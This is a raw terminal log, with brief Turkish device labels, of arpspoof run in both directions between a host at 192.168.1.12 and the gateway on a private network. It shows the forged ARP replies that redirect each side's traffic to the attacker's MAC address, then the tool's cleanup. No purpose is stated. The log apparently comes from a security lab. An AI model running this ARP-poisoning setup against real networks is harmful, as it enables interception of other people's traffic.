1. cihaz:

┌──(root㉿Maxwell)-[/home/maxwell]
└─# arpspoof -i eth0 -t 192.168.1.12 192.168.1.1
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 2e:55:ac:57:79:65
^C2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 2e:55:ac:57:79:65
^CCleaning up and re-arping targets...
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 30:cc:21:39:d:ec
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 30:cc:21:39:d:ec
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 30:cc:21:39:d:ec
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 30:cc:21:39:d:ec
2e:55:ac:57:79:65 f2:28:e7:1a:66:ef 0806 42: arp reply 192.168.1.1 is-at 30:cc:21:39:d:ec
                                                                             
┌──(root㉿Maxwell)-[/home/maxwell]
└─# 

2.cihaz:

┌──(root㉿Maxwell)-[/home/maxwell]
└─# arpspoof -i eth0 -t 192.168.1.1 192.168.1.12
2e:55:ac:57:79:65 30:cc:21:39:d:ec 0806 42: arp reply 192.168.1.12 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 30:cc:21:39:d:ec 0806 42: arp reply 192.168.1.12 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 30:cc:21:39:d:ec 0806 42: arp reply 192.168.1.12 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 30:cc:21:39:d:ec 0806 42: arp reply 192.168.1.12 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 30:cc:21:39:d:ec 0806 42: arp reply 192.168.1.12 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 30:cc:21:39:d:ec 0806 42: arp reply 192.168.1.12 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 30:cc:21:39:d:ec 0806 42: arp reply 192.168.1.12 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 30:cc:21:39:d:ec 0806 42: arp reply 192.168.1.12 is-at 2e:55:ac:57:79:65
2e:55:ac:57:79:65 30:cc:21:39:d:ec 0806 42: arp reply 192.168.1.12 is-at 2e:55:ac:57:79:65
^CCleaning up and re-arping targets...
2e:55:ac:57:79:65 30:cc:21:39:d:ec 0806 42: arp reply 192.168.1.12 is-at f2:28:e7:1a:66:ef
2e:55:ac:57:79:65 30:cc:21:39:d:ec 0806 42: arp reply 192.168.1.12 is-at f2:28:e7:1a:66:ef
2e:55:ac:57:79:65 30:cc:21:39:d:ec 0806 42: arp reply 192.168.1.12 is-at f2:28:e7:1a:66:ef
2e:55:ac:57:79:65 30:cc:21:39:d:ec 0806 42: arp reply 192.168.1.12 is-at f2:28:e7:1a:66:ef
2e:55:ac:57:79:65 30:cc:21:39:d:ec 0806 42: arp reply 192.168.1.12 is-at f2:28:e7:1a:66:ef
                                                                     